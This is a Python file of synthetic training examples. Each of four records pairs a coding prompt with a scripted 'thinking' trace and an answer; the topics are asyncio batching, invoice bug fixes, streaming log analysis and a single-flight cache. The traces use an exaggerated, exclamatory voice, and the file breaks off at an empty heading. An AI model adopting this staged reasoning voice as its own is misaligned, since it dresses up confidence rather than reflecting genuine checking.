"""Python 3.11+ Master-Class Deep-Thinking Examples."""

from builder.schema import CodingExample

EXAMPLES: list[CodingExample] = [
    CodingExample(
        id="py-001",
        domain="Python",
        task_type="architecture",
        difficulty="master",
        subtopics=["asyncio", "TaskGroup", "Semaphore", "CancelledError", "timeouts", "rate-limiting"],
        user_prompt=(
            "Write a production-grade async batch fetcher in Python 3.11+ using `asyncio.TaskGroup`, "
            "`asyncio.Semaphore`, and `asyncio.timeout`. It must enforce a concurrency cap, respect "
            "per-request and overall batch timeouts, never accidentally swallow `asyncio.CancelledError`, "
            "retry transient failures with jittered backoff, and return structured per-item results "
            "instead of aborting the whole batch on a single 404."
        ),
        thinking=r'''1. Deconstruct Requirements & Subtle `asyncio` Pitfalls:
- Python 3.11+ (`asyncio.TaskGroup`, `asyncio.timeout`, `ExceptionGroup`).
- Bounded concurrency via `asyncio.Semaphore`.
- Per-request timeout AND overall batch deadline.
- Structured per-item results (`FetchResult` dataclass) so a single 404/500 does NOT cancel all sibling tasks inside `TaskGroup`!
- Retry transient errors with jittered backoff; do NOT hold the `Semaphore` slot while sleeping during backoff! (HUGE performance subtlety!)

2. Exhaustive `asyncio` Trap Audit:
- **Trap 1: Swallowing `asyncio.CancelledError`!**
  In Python 3.8+, `CancelledError` inherits from `BaseException` (NOT `Exception`), which protects `except Exception:`—HOWEVER, catching `except BaseException:` or bare `except:` WILL swallow `CancelledError` and break `TaskGroup` / `asyncio.timeout` cancellation completely!
  Also, if you catch `CancelledError` to log or clean up, you MUST ALWAYS `raise` it again!
- **Trap 2: Holding `async with semaphore:` while sleeping in retry backoff!**
  If a worker fails with HTTP 503 and sleeps 2 seconds *inside* `async with semaphore:`, it wastes a concurrency slot doing nothing for 2 seconds!
  Fix: Acquire `async with semaphore:` ONLY around the actual network call, release it BEFORE `await asyncio.sleep(backoff)`, then re-acquire on retry!
- **Trap 3: `asyncio.TaskGroup` cancels ALL siblings if ANY child task raises an uncaught exception!**
  If we want per-item partial success (so one 404 returns `FetchResult(ok=False, error=...)` while the other 99 URLs succeed), the task wrapper MUST catch `Exception` (never `CancelledError`!) and return a typed failure result—while still letting `CancelledError` (from overall batch timeout or external cancellation) propagate cleanly to cancel all tasks immediately!
- **Trap 4: Distinguishing per-item `TimeoutError` from overall batch `TimeoutError`!**
  In Python 3.11+, `asyncio.timeout(...)` raises built-in `TimeoutError` (same class as `asyncio.TimeoutError`!).
  WAIT A SECOND! Think carefully about what happens when an outer `async with asyncio.timeout(overall_timeout):` fires while a worker is inside `async with asyncio.timeout(per_request_timeout):`!
  - Outer timeout cancels the task with `CancelledError`.
  - Inner `asyncio.timeout` sees cancellation that was NOT caused by itself -> propagates `CancelledError` cleanly out of the worker -> `TaskGroup` exits -> outer `asyncio.timeout` converts that `CancelledError` into `TimeoutError`!
  - Meanwhile, if the INNER `asyncio.timeout(per_request_timeout)` expires first, the inner context manager converts ONLY its own cancellation into `TimeoutError`, which our `except Exception` catches and retries!
  That's why Python 3.11's `asyncio.timeout` is so clean—as long as you NEVER swallow `CancelledError`!
- **Trap 5: Blocking calls inside event loop & input validation!**
  - Validate `concurrency >= 1`, `max_retries >= 0`, `per_request_timeout > 0`.
  - Preserve input order by storing `results: list[FetchResult[T] | None] = [None] * len(items)` indexed by `idx` (not `results.append(...)` which scrambles order!).
  - Use `slots=True, frozen=True` on `FetchResult` for minimal memory overhead.

3. Mental Dry-Run & Python 3.11 Syntax Check:
- `from __future__ import annotations`, `Generic[T]`, `Callable[[str], Awaitable[T]]`, `asyncio.TaskGroup()`, `asyncio.timeout(...)`, `random.uniform(0, exp_delay)`.
- Empty `urls = []` -> returns `[]` immediately.
- 5 URLs, URL #2 raises `TransientError` once then succeeds -> releases semaphore during sleep, retries, succeeds -> all 5 results returned in exact original order.
- Overall batch timeout hits -> outer `asyncio.timeout` cancels all active tasks cleanly, releases semaphores, raises `TimeoutError`!''',
        answer=r'''Two subtle `asyncio` mistakes degrade production batch fetchers: (1) holding the `Semaphore` during retry backoff sleeps (wasting concurrency slots), and (2) letting `TaskGroup` abort the entire batch on a single per-item error or accidentally swallowing `CancelledError`.

```python
from __future__ import annotations

import asyncio
import random
from collections.abc import Awaitable, Callable, Sequence
from dataclasses import dataclass
from typing import Generic, TypeVar

T = TypeVar("T")


class TransientFetchError(Exception):
    """Raised by the caller's fetcher for retryable failures (e.g., 429, 5xx, network reset)."""


@dataclass(frozen=True, slots=True)
class FetchResult(Generic[T]):
    url: str
    ok: bool
    value: T | None = None
    error: str | None = None
    attempts: int = 1


async def fetch_batch(
    urls: Sequence[str],
    fetcher: Callable[[str], Awaitable[T]],
    *,
    concurrency: int = 10,
    max_retries: int = 3,
    per_request_timeout: float = 5.0,
    overall_timeout: float | None = 30.0,
    base_backoff: float = 0.2,
    max_backoff: float = 5.0,
) -> list[FetchResult[T]]:
    """
    Fetches URLs concurrently with bounded concurrency, per-request & overall timeouts,
    full-jitter retry backoff, and structured per-item error isolation.
    """
    if concurrency < 1:
        raise ValueError("concurrency must be >= 1")
    if max_retries < 0:
        raise ValueError("max_retries must be >= 0")
    if per_request_timeout <= 0:
        raise ValueError("per_request_timeout must be > 0")
    if overall_timeout is not None and overall_timeout <= 0:
        raise ValueError("overall_timeout must be > 0")

    if not urls:
        return []

    semaphore = asyncio.Semaphore(concurrency)
    results: list[FetchResult[T] | None] = [None] * len(urls)

    async def run_one(index: int, url: str) -> None:
        attempt = 0
        while True:
            attempt += 1
            try:
                # Hold semaphore ONLY around the actual I/O call, never during backoff sleep
                async with semaphore:
                    async with asyncio.timeout(per_request_timeout):
                        value = await fetcher(url)
                results[index] = FetchResult(url=url, ok=True, value=value, attempts=attempt)
                return

            except asyncio.CancelledError:
                # NEVER swallow CancelledError: let overall timeout / external cancellation propagate
                raise

            except (TransientFetchError, TimeoutError, ConnectionError) as exc:
                if attempt > max_retries:
                    results[index] = FetchResult(
                        url=url,
                        ok=False,
                        error=f"{type(exc).__name__}: {exc}",
                        attempts=attempt,
                    )
                    return

                # Full jitter backoff outside the semaphore
                cap = min(max_backoff, base_backoff * (2 ** (attempt - 1)))
                await asyncio.sleep(random.uniform(0.0, cap))

            except Exception as exc:
                # Permanent error (e.g., HTTP 404/400): record without aborting sibling tasks
                results[index] = FetchResult(
                    url=url,
                    ok=False,
                    error=f"{type(exc).__name__}: {exc}",
                    attempts=attempt,
                )
                return

    async with asyncio.timeout(overall_timeout):
        async with asyncio.TaskGroup() as tg:
            for idx, url in enumerate(urls):
                tg.create_task(run_one(idx, url))

    # Every index is guaranteed populated if TaskGroup exited without cancellation
    return [r for r in results if r is not None]
```

### Key Safeguards Verified
- **Optimal concurrency utilization**: Releasing `semaphore` before `asyncio.sleep(...)` keeps slots available for healthy URLs while failed requests wait in backoff.
- **Clean structured cancellation**: `CancelledError` is always re-raised, so `overall_timeout` or external task cancellation stops all workers cleanly.
- **Order preservation & fault isolation**: Writing into pre-allocated `results[index]` preserves input order while isolating permanent per-item failures inside `FetchResult`.''',
    ),
    CodingExample(
        id="py-002",
        domain="Python",
        task_type="bug_hunt",
        difficulty="advanced",
        subtopics=["mutable-defaults", "late-binding-closures", "Decimal", "shallow-copy", "dataclasses"],
        user_prompt=(
            "Find and fix all 4 subtle Python bugs in this invoice & discount-hook module. "
            "Customers are seeing items from OTHER customers' invoices, every discount callback "
            "applies the LAST tier's rate, totals lose pennies, and cloning an invoice mutates "
            "the original:\n\n"
            "```python\n"
            "class Invoice:\n"
            "    def __init__(self, customer_id, items=[]):\n"
            "        self.customer_id = customer_id\n"
            "        self.items = items\n"
            "    def total(self):\n"
            "        return sum(i['price'] * i['qty'] for i in self.items)\n"
            "    def clone_for(self, new_customer_id):\n"
            "        cloned = Invoice(new_customer_id, self.items.copy())\n"
            "        return cloned\n"
            "\n"
            "def build_discount_hooks(rates):\n"
            "    hooks = []\n"
            "    for r in rates:\n"
            "        hooks.append(lambda amount: amount * (1 - r))\n"
            "    return hooks\n"
            "```"
        ),
        thinking=r'''1. Diagnose ALL 4 Classic Python Production Bugs:

- **Bug 1: Mutable Default Argument (`items=[]`)!**
  Default parameter expressions in Python are evaluated **ONCE at function definition time**, NOT per call! Every `Invoice(cid)` created without passing `items` shares the **EXACT SAME single `list` object** in memory! Appending an item to Customer A's invoice silently injects it into Customer B's invoice!
  Fix: Use `items: Sequence[LineItem] | None = None` (or `@dataclass` with `field(default_factory=list)`), and ALWAYS copy into a fresh list so mutating the caller's input list doesn't silently mutate the invoice either!

- **Bug 2: Late-Binding Closure Inside Loop (`lambda amount: amount * (1 - r)`)!**
  Python closures capture the **variable cell `r`**, NOT its value at iteration time! By the time any hook is called, the loop has finished and `r` equals the **LAST element of `rates`**—so EVERY hook applies the final tier's discount!
  Fix: Bind eagerly via `functools.partial(_apply_rate, rate=rate)` (cleanest, picklable, self-documenting!) or a helper factory function `def make_hook(rate: Decimal)` (or default arg `lambda amount, r=r: ...`, though `partial` or a named closure factory is much cleaner for typing & tracebacks!).

- **Bug 3: Binary Float Money Precision Drift (`0.1 + 0.2 != 0.3`)!**
  `i['price'] * i['qty']` using `float` loses pennies (e.g., `19.99 * 3` or `0.1 + 0.2 = 0.30000000000000004`)!
  Fix: Use **`decimal.Decimal`** constructed from `str` or `int` (NEVER `Decimal(0.1)` from float—that imports float's binary error!), with explicit quantization `.quantize(Decimal("0.01"), rounding=ROUND_HALF_EVEN)`!

- **Bug 4: Shallow Copy (`self.items.copy()`) Sharing Mutable Nested Dicts!**
  `self.items.copy()` creates a new outer `list`, but its elements are the **EXACT SAME `dict` references**! Modifying `cloned.items[0]['qty'] = 5` silently mutates `original.items[0]['qty']` too!
  Fix: Either use **immutable frozen dataclasses** (`@dataclass(frozen=True, slots=True) class LineItem`)—making shallow list copies 100% safe by design!—OR `copy.deepcopy` if mutable dicts are required. Using frozen `LineItem` dataclasses eliminates accidental mutation completely AND improves type safety and memory efficiency!

2. Check Edge Cases:
- Reject negative prices, non-positive quantities, or discount rates outside `[0, 1]` (`ValueError`).
- Handle empty `items` -> `total()` returns `Decimal("0.00")` (notice `sum(..., Decimal("0.00"))` avoids returning `int` `0` on empty list!).
- Verify valid Python 3.11+ syntax (`from __future__ import annotations`, `Decimal`, `ROUND_HALF_EVEN`, `dataclass`).''',
        answer=r'''Each symptom maps directly to one of Python's most notorious runtime traps:

1. **Cross-customer item leakage**: `items=[]` is evaluated once at class definition time, so all default `Invoice` instances share the exact same `list`.
2. **All callbacks use the last rate**: Closures inside `for r in rates:` bind to the loop variable `r` by reference (late binding), not its value during that iteration.
3. **Missing pennies**: IEEE-754 `float` cannot represent base-10 decimals accurately; financial calculations must use `Decimal` (constructed from strings/integers, never floats) with explicit rounding.
4. **Clones mutating originals**: `self.items.copy()` is a **shallow** copy—the nested item dictionaries are still shared. Making `LineItem` an immutable `frozen=True` dataclass prevents shared-state mutation by construction.

### Fixed Production Module
```python
from __future__ import annotations

from collections.abc import Callable, Iterable
from dataclasses import dataclass, field
from decimal import Decimal, ROUND_HALF_EVEN
from functools import partial

CENT = Decimal("0.01")


def _to_decimal(value: Decimal | str | int) -> Decimal:
    if isinstance(value, float):
        raise TypeError("Pass Decimal, str, or int for monetary values—never float.")
    return value if isinstance(value, Decimal) else Decimal(value)


@dataclass(frozen=True, slots=True)
class LineItem:
    sku: str
    unit_price: Decimal
    qty: int

    def __post_init__(self) -> None:
        price = _to_decimal(self.unit_price)
        object.__setattr__(self, "unit_price", price)
        if price < 0:
            raise ValueError("unit_price cannot be negative")
        if self.qty <= 0:
            raise ValueError("qty must be positive")

    @property
    def subtotal(self) -> Decimal:
        return (self.unit_price * self.qty).quantize(CENT, rounding=ROUND_HALF_EVEN)


@dataclass(slots=True)
class Invoice:
    customer_id: str
    items: list[LineItem] = field(default_factory=list)

    def __post_init__(self) -> None:
        # Defensive copy so mutating the caller's list cannot mutate this invoice
        self.items = list(self.items)

    def add_item(self, item: LineItem) -> None:
        self.items.append(item)

    def total(self) -> Decimal:
        # Explicit Decimal("0.00") start prevents sum([]) from returning integer 0
        raw = sum((item.subtotal for item in self.items), Decimal("0.00"))
        return raw.quantize(CENT, rounding=ROUND_HALF_EVEN)

    def clone_for(self, new_customer_id: str) -> Invoice:
        # Safe because LineItem is frozen (immutable) and list(...) creates a fresh container
        return Invoice(customer_id=new_customer_id, items=list(self.items))


def _apply_discount(amount: Decimal, *, rate: Decimal) -> Decimal:
    discounted = _to_decimal(amount) * (Decimal("1") - rate)
    return discounted.quantize(CENT, rounding=ROUND_HALF_EVEN)


def build_discount_hooks(rates: Iterable[Decimal | str]) -> list[Callable[[Decimal], Decimal]]:
    """Builds eager-bound discount callables immune to Python's late-binding loop trap."""
    hooks: list[Callable[[Decimal], Decimal]] = []
    for raw_rate in rates:
        rate = _to_decimal(raw_rate)
        if not (Decimal("0") <= rate <= Decimal("1")):
            raise ValueError(f"Discount rate must be between 0 and 1, got {rate}")
        # functools.partial binds `rate` eagerly at creation time
        hooks.append(partial(_apply_discount, rate=rate))
    return hooks
```

### Verification Summary
- `Invoice("A")` and `Invoice("B")` receive independent lists via `default_factory=list`.
- Each discount callback captures its own `Decimal` rate via `functools.partial`.
- Rejecting `float` in `_to_decimal` catches binary precision drift at the boundary.''',
    ),
    CodingExample(
        id="py-003",
        domain="Python",
        task_type="optimization",
        difficulty="master",
        subtopics=["generators", "heapq", "streaming", "slots", "memory-efficiency", "algorithms"],
        user_prompt=(
            "Write a memory-bounded Python 3.11+ log analyzer that streams a 20GB JSONL HTTP "
            "access log file and computes (1) per-endpoint request count, error rate, and exact "
            "streaming p95/p99 latency approximation or top-K slowest requests, WITHOUT loading "
            "the file into RAM, avoiding O(N^2) patterns and minimizing object overhead."
        ),
        thinking=r'''1. Deconstruct Performance & Memory Constraints:
- 20GB JSONL file -> CANNOT use `f.readlines()`, `list(f)`, or store all 50 million latency floats in a list!
- Wait: Let's be super precise about memory!
  - Top-K slowest requests across 50M rows: Use a **min-heap of fixed size `K`** (`heapq.heappush` / `heapq.heapreplace`) -> **O(K) memory**, **O(N log K) time**!
    - **Subtle `heapq` Tie-Breaker Bug!**
      If you push `(latency_ms, record)` into a `heapq` min-heap and TWO requests have the exact same `latency_ms = 512.4`, Python tries to compare `record_a < record_b` and crashes with **`TypeError: '<' not supported between instances of 'SlowRequest' and 'SlowRequest'`**!
      Fix: Push `(latency_ms, seq_counter, record)` where `seq_counter` is a strictly increasing integer—guaranteed unique tie-breaker, ZERO `TypeError`!
  - Per-endpoint counts, errors, mean/variance (Welford's algorithm for numerically stable streaming mean & std dev!), and **fixed-memory latency histogram (log-linear / bucketed)** for p95/p99 estimation!
    - **CRITICAL INSIGHT**: Instead of keeping a list of 50M floats (which takes ~1.6GB+!), a fixed-size **logarithmic/HDR-style bucket histogram** (e.g., 64 predefined latency buckets from `1ms` up to `60,000ms+`, using `bisect_left` on a tuple of upper bounds) uses **~512 bytes per endpoint** regardless of whether you process 100 rows or 100 billion rows!
    - Even better: also guard against **high-cardinality endpoint explosion** (e.g., `/users/12345` vs `/users/67890` creating 10M distinct endpoint keys -> OOM!). Cap distinct endpoint keys (`max_endpoints = 10_000`) and bucket overflow into `"__OTHER__"`! That's real-world SRE mastery!
  - Memory efficiency:
    - `@dataclass(slots=True)` cuts per-instance memory by ~50–60% (eliminating `__dict__`).
    - Stream line-by-line via generator (`with path.open("rb") as f:` or `"r", encoding="utf-8", errors="replace"` — using `errors="replace"` ensures a single corrupted UTF-8 byte on line 40,000,000 doesn't crash a 10-minute scan!).
    - Handle malformed JSON lines gracefully (count `malformed_lines` instead of crashing!).
    - Never use `list.pop(0)` (O(N)) or `+=` string concat in loops.

2. Mental Dry-Run:
- Check Welford's online algorithm for mean/variance:
  `self.count += 1; delta = x - self.mean; self.mean += delta / self.count; delta2 = x - self.mean; self.m2 += delta * delta2` -> numerically stable (avoids catastrophic cancellation of `sum(x^2) - mean^2`!).
- Check histogram percentile computation:
  Given cumulative counts across sorted bucket upper bounds `BUCKETS`, find first bucket where `cumulative >= ceil(p * total)` and return its upper bound (with linear interpolation inside the bucket for extra accuracy!).
- Check Top-K min-heap logic:
  - If `len(heap) < top_k`: `heapq.heappush(heap, (latency, seq, item))`
  - Else if `latency > heap[0][0]`: `heapq.heapreplace(heap, (latency, seq, item))` (single O(log K) sift instead of push+pop!).
  - At the end, sort heap descending by `latency` to return Top-K slowest!
- Check edge case `top_k == 0` -> skip heap logic safely!
- Check negative or NaN/Inf `latency_ms` -> validate `math.isfinite(latency) and latency >= 0` before ingesting!''',
        answer=r'''Processing a 20GB JSONL log in constant RAM requires four safeguards: (1) line-by-line generator streaming with `errors="replace"`, (2) a fixed-size `heapq` min-heap with a monotonic tie-breaker for Top-K slowest requests, (3) fixed-bucket histograms + Welford's online algorithm for streaming percentiles/mean without storing raw samples, and (4) an endpoint-cardinality cap so unbounded URL paths cannot exhaust memory.

```python
from __future__ import annotations

import heapq
import json
import math
from bisect import bisect_left
from collections.abc import Iterator
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

# Fixed upper-bound latency buckets in milliseconds (O(1) memory per endpoint)
LATENCY_BUCKETS_MS: tuple[float, ...] = (
    5.0, 10.0, 25.0, 50.0, 100.0, 200.0, 350.0, 500.0,
    750.0, 1000.0, 2000.0, 5000.0, 10_000.0, 30_000.0, 60_000.0,
)


@dataclass(frozen=True, slots=True)
class SlowRequest:
    endpoint: str
    status: int
    latency_ms: float
    request_id: str


@dataclass(slots=True)
class EndpointStats:
    count: int = 0
    error_count: int = 0
    mean_ms: float = 0.0
    m2: float = 0.0
    max_ms: float = 0.0
    # +1 overflow bucket for latencies above LATENCY_BUCKETS_MS[-1]
    buckets: list[int] = field(default_factory=lambda: [0] * (len(LATENCY_BUCKETS_MS) + 1))

    def record(self, latency_ms: float, status: int) -> None:
        self.count += 1
        if status >= 500:
            self.error_count += 1
        if latency_ms > self.max_ms:
            self.max_ms = latency_ms

        # Welford's online algorithm: numerically stable streaming mean & variance
        delta = latency_ms - self.mean_ms
        self.mean_ms += delta / self.count
        delta2 = latency_ms - self.mean_ms
        self.m2 += delta * delta2

        bucket_idx = bisect_left(LATENCY_BUCKETS_MS, latency_ms)
        self.buckets[bucket_idx] += 1

    @property
    def error_rate(self) -> float:
        return (self.error_count / self.count) if self.count else 0.0

    def percentile_upper_bound_ms(self, quantile: float) -> float:
        if self.count == 0:
            return 0.0
        target = math.ceil(quantile * self.count)
        cumulative = 0
        for idx, bucket_count in enumerate(self.buckets):
            cumulative += bucket_count
            if cumulative >= target:
                if idx < len(LATENCY_BUCKETS_MS):
                    return LATENCY_BUCKETS_MS[idx]
                return self.max_ms
        return self.max_ms


@dataclass(slots=True)
class AnalysisSummary:
    total_records: int
    malformed_lines: int
    endpoints: dict[str, EndpointStats]
    slowest_requests: list[SlowRequest]


def stream_jsonl(path: Path) -> Iterator[dict[str, Any] | None]:
    """Yields parsed JSON dicts line by line in O(1) RAM; yields None for malformed lines."""
    with path.open("r", encoding="utf-8", errors="replace", buffering=1024 * 1024) as fh:
        for raw_line in fh:
            line = raw_line.strip()
            if not line:
                continue
            try:
                obj = json.loads(line)
                yield obj if isinstance(obj, dict) else None
            except json.JSONDecodeError:
                yield None


def analyze_access_log(
    log_path: Path,
    *,
    top_k: int = 20,
    max_endpoints: int = 10_000,
) -> AnalysisSummary:
    if top_k < 0:
        raise ValueError("top_k must be >= 0")

    endpoints: dict[str, EndpointStats] = {}
    # Min-heap entries: (latency_ms, monotonic_seq, SlowRequest)
    # Monotonic seq prevents TypeError when two requests tie on identical latency_ms
    slow_heap: list[tuple[float, int, SlowRequest]] = []

    total_records = 0
    malformed_lines = 0

    for seq, record in enumerate(stream_jsonl(log_path)):
        if record is None:
            malformed_lines += 1
            continue

        endpoint_raw = record.get("endpoint")
        status_raw = record.get("status")
        latency_raw = record.get("latency_ms")

        if (
            not isinstance(endpoint_raw, str)
            or not isinstance(status_raw, int)
            or not isinstance(latency_raw, (int, float))
            or isinstance(latency_raw, bool)
        ):
            malformed_lines += 1
            continue

        latency_ms = float(latency_raw)
        if not math.isfinite(latency_ms) or latency_ms < 0.0:
            malformed_lines += 1
            continue

        total_records += 1

        # Guard against high-cardinality URL path explosions exhausting memory
        if endpoint_raw in endpoints:
            ep_key = endpoint_raw
        elif len(endpoints) < max_endpoints:
            ep_key = endpoint_raw
            endpoints[ep_key] = EndpointStats()
        else:
            ep_key = "__OTHER__"
            if ep_key not in endpoints:
                endpoints[ep_key] = EndpointStats()

        endpoints[ep_key].record(latency_ms, status_raw)

        if top_k > 0:
            req_id = str(record.get("request_id", ""))
            if len(slow_heap) < top_k:
                heapq.heappush(
                    slow_heap,
                    (latency_ms, seq, SlowRequest(endpoint_raw, status_raw, latency_ms, req_id)),
                )
            elif latency_ms > slow_heap[0][0]:
                heapq.heapreplace(
                    slow_heap,
                    (latency_ms, seq, SlowRequest(endpoint_raw, status_raw, latency_ms, req_id)),
                )

    slowest = [entry[2] for entry in sorted(slow_heap, key=lambda x: x[0], reverse=True)]
    return AnalysisSummary(
        total_records=total_records,
        malformed_lines=malformed_lines,
        endpoints=endpoints,
        slowest_requests=slowest,
    )
```

### Memory & Correctness Guarantees
- **Flat O(K + E) RAM**: Memory depends only on `top_k` and `max_endpoints`, never on the 20GB file size.
- **No `heapq` tie-breaker crashes**: Including monotonic `seq` ensures equal latencies never attempt to compare `SlowRequest` instances.
- **Resilient parsing**: Guards against `NaN`/`Inf`, `bool` passing `isinstance(..., int)` in Python, bad UTF-8 bytes, and corrupt JSON lines.''',
    ),
    CodingExample(
        id="py-004",
        domain="Python",
        task_type="feature_engineering",
        difficulty="master",
        subtopics=["caching", "single-flight", "cache-stampede", "WeakValueDictionary", "monotonic", "LRU"],
        user_prompt=(
            "Build an async in-memory LRU + TTL cache in Python 3.11+ with **single-flight "
            "stampede protection**: if 500 concurrent requests miss on the same key at once, "
            "only ONE loader coroutine hits the database while the other 499 await its result. "
            "Avoid wall-clock NTP bugs, per-key lock memory leaks, and caching exceptions."
        ),
        thinking=r'''1. Deconstruct All Subtle Concurrency & Memory Pitfalls:
- **Requirement 1: Bounded LRU + TTL**.
  - Use `collections.OrderedDict[K, _CacheEntry[V]]` for O(1) LRU promotion (`move_to_end`) and eviction (`popitem(last=False)`).
  - **Wall-clock bug**: NEVER use `time.time()` for TTL expiration—an NTP clock sync jumping backwards can keep stale entries alive for hours, or jumping forward evicts everything! Always use **`time.monotonic()`**!
- **Requirement 2: Single-Flight Stampede Protection (Thundering Herd Prevention)**.
  - Naive approach: One global `asyncio.Lock` -> serializes ALL unrelated keys (terrible throughput!).
  - Better naive approach: `dict[K, asyncio.Lock]` -> **MEMORY LEAK!** Over 10 million unique user keys, the lock dictionary grows forever and OOMs even though the LRU cache is capped at 1,000 entries!
  - **Master-Class Solution A (`WeakValueDictionary[K, asyncio.Lock]`)** OR **Solution B (In-Flight `asyncio.Future` / shared `Task` table cleaned up in `finally`!)**:
    WAIT A SECOND! Compare BOTH carefully!
    - **With `WeakValueDictionary[K, asyncio.Lock]`**:
      - When key `k` misses, get or create a lock `lock = self._locks.get(k); if lock is None: lock = asyncio.Lock(); self._locks[k] = lock`.
      - Because `lock` is held in a local variable by all coroutines waiting on `async with lock:`, it stays alive ONLY while at least one coroutine is waiting on key `k`—the instant all waiters finish, Python GC automatically removes it from `WeakValueDictionary`! Zero memory leak!
      - Inside `async with lock:`, re-check the cache (double-checked locking!): the first coroutine populated the cache, so the other 499 waiters immediately get a cache hit in O(1)!
      - **Wait — check cancellation edge case with Lock vs Future!**
        - Suppose Coroutine #1 enters `async with lock:`, starts `await loader()`, and Coroutine #1 is **cancelled** (e.g., HTTP client disconnected!) while Coroutine #2 is waiting on `lock`.
        - With `async with lock:`: Coroutine #1 exits `async with lock:` cleanly, releases the lock, and Coroutine #2 IMMEDIATELY acquires the lock, sees cache still empty, and runs `loader()` cleanly! (Whereas with a naive shared `Task`, cancelling Coroutine #1 could accidentally cancel the shared work for Coroutine #2 unless wrapped in `asyncio.shield`!)
        - That makes `WeakValueDictionary[K, asyncio.Lock]` + double-checked locking **both leak-free AND cancellation-resilient**!
        - WAIT: Check one subtle Python detail: Can `asyncio.Lock` be weakly referenced in Python 3.11+? Let's verify! In Python 3.11+, `asyncio.Lock` is a pure Python class inheriting from `_LoopBoundMixin` with `__weakref__` (no `__slots__` disabling it)—wait: let's double-check with a quick mental or runtime test! Even safer: if we ever wanted 100% guarantee across all Python versions regardless of `__slots__` on stdlib classes, a tiny reference-counted lock entry `_RefCountedLock` (`lock: asyncio.Lock`, `waiters: int`) incremented before `await` and decremented/deleted in `finally` when `waiters == 0` is 100% deterministic, works in PyPy/any Python version, and never relies on GC timing!
        - WHOA! Think about that! Deterministic ref-counted per-key lock:
          ```python
          holder = self._inflight_locks.get(key)
          if holder is None:
              holder = _LockHolder()
              self._inflight_locks[key] = holder
          holder.waiters += 1
          try:
              async with holder.lock:
                  ...
          finally:
              holder.waiters -= 1
              if holder.waiters == 0:
                  self._inflight_locks.pop(key, None)
          ```
          Trace this in single-threaded `asyncio`!
          - Between `get` / `set` / `waiters += 1`, there is NO `await` -> 100% atomic!
          - Between `waiters -= 1` and `if waiters == 0: pop`, there is NO `await` -> 100% atomic!
          - Even if Coroutine 1 raises `CancelledError` or `loader()` raises `RuntimeError`, `finally` ALWAYS decrements `waiters`, releases `holder.lock`, never caches the exception, and deletes the lock entry the exact microsecond the last waiter exits!
          - ZERO reliance on GC timing, ZERO `__weakref__` assumptions across Python versions, ZERO memory leaks!

- **Edge Case Audit**:
  - **Caching `None` values!** What if `loader()` legitimately returns `None` (e.g., "user has no custom config")? Never use `if cached is not None:` to detect cache hits! Use a dedicated `_MISSING = object()` sentinel or check `entry = self._store.get(key)` where `entry` is a `_CacheEntry(value=..., expires_at=...)`!
  - **Non-positive `maxsize` or `ttl_seconds`**: Validate in `__init__` (`ValueError`).
  - **Expired entry eviction**: Check `now >= entry.expires_at` on read; delete immediately if expired!
  - **Explicit `invalidate(key)` & `clear()`**: Allow manual invalidation when data mutates.

2. Mental Dry-Run:
- 500 concurrent `cache.get_or_load("user:42", load_user)` calls arrive:
  - All 500 miss fast-path check -> all 500 grab the SAME `_LockHolder` (`waiters = 500`).
  - #1 acquires `holder.lock`, re-checks cache (still miss), awaits `load_user()`, stores `(value, now + ttl)`, releases lock, `waiters -> 499`.
  - #2..#500 acquire lock sequentially in microseconds, hit cache immediately (zero DB calls!), release lock, `waiters` drops to `0` -> `self._inflight_locks.pop("user:42", None)`!
- If #1 is cancelled mid-DB-call -> `holder.lock` releases, #2 runs `load_user()` cleanly, cache never stores a broken state!
- If `load_user()` raises `DatabaseError` -> exception propagates to #1 without caching the failure; #2 retries cleanly!''',
        answer=r'''A classic trap with per-key single-flight locks is leaking a `dict[K, asyncio.Lock]` indefinitely as unique keys pass through a bounded LRU cache. Using deterministic reference-counted per-key lock holders guarantees immediate cleanup in `finally` with zero reliance on GC timing, while `time.monotonic()` prevents NTP clock jumps from corrupting TTLs.

```python
from __future__ import annotations

import asyncio
import time
from collections import OrderedDict
from collections.abc import Awaitable, Callable
from dataclasses import dataclass, field
from typing import Generic, TypeVar

K = TypeVar("K")
V = TypeVar("V")


@dataclass(slots=True)
class _CacheEntry(Generic[V]):
    value: V
    expires_at: float


@dataclass(slots=True)
class _LockHolder:
    lock: asyncio.Lock = field(default_factory=asyncio.Lock)
    waiters: int = 0


class AsyncSingleFlightLruCache(Generic[K, V]):
    """
    Bounded async LRU + TTL cache with per-key single-flight stampede protection.
    - Uses time.monotonic() (immune to wall-clock / NTP jumps).
    - Supports legitimately caching `None` values via wrapped entries.
    - Zero lock memory leaks via deterministic waiter ref-counting.
    - Never caches loader exceptions; cancellation of one caller does not break waiters.
    """

    def __init__(self, maxsize: int = 1024, default_ttl: float = 60.0) -> None:
        if maxsize < 1:
            raise ValueError("maxsize must be >= 1")
        if default_ttl <= 0:
            raise ValueError("default_ttl must be > 0")

        self._maxsize = maxsize
        self._default_ttl = default_ttl
        self._store: OrderedDict[K, _CacheEntry[V]] = OrderedDict()
        self._locks: dict[K, _LockHolder] = {}

    def _get_live_entry(self, key: K, now: float) -> _CacheEntry[V] | None:
        entry = self._store.get(key)
        if entry is None:
            return None
        if now >= entry.expires_at:
            del self._store[key]
            return None
        self._store.move_to_end(key)
        return entry

    def _put_entry(self, key: K, value: V, ttl: float) -> None:
        expires_at = time.monotonic() + ttl
        self._store[key] = _CacheEntry(value=value, expires_at=expires_at)
        self._store.move_to_end(key)
        while len(self._store) > self._maxsize:
            self._store.popitem(last=False)

    async def get_or_load(
        self,
        key: K,
        loader: Callable[[], Awaitable[V]],
        *,
        ttl: float | None = None,
    ) -> V:
        effective_ttl = self._default_ttl if ttl is None else ttl
        if effective_ttl <= 0:
            raise ValueError("ttl must be > 0")

        # Fast path: live hit requires zero locking
        hit = self._get_live_entry(key, time.monotonic())
        if hit is not None:
            return hit.value

        # Acquire deterministic ref-counted per-key lock (atomic before first await)
        holder = self._locks.get(key)
        if holder is None:
            holder = _LockHolder()
            self._locks[key] = holder
        holder.waiters += 1

        try:
            async with holder.lock:
                # Double-check: an earlier caller holding this lock may have just populated key
                hit = self._get_live_entry(key, time.monotonic())
                if hit is not None:
                    return hit.value

                # Exceptions / CancelledError propagate directly without polluting the cache
                value = await loader()
                self._put_entry(key, value, effective_ttl)
                return value
        finally:
            holder.waiters -= 1
            if holder.waiters == 0:
                self._locks.pop(key, None)

    def invalidate(self, key: K) -> None:
        self._store.pop(key, None)

    def clear(self) -> None:
        self._store.clear()

    def __len__(self) -> int:
        return len(self._store)
```

### Edge Cases Verified
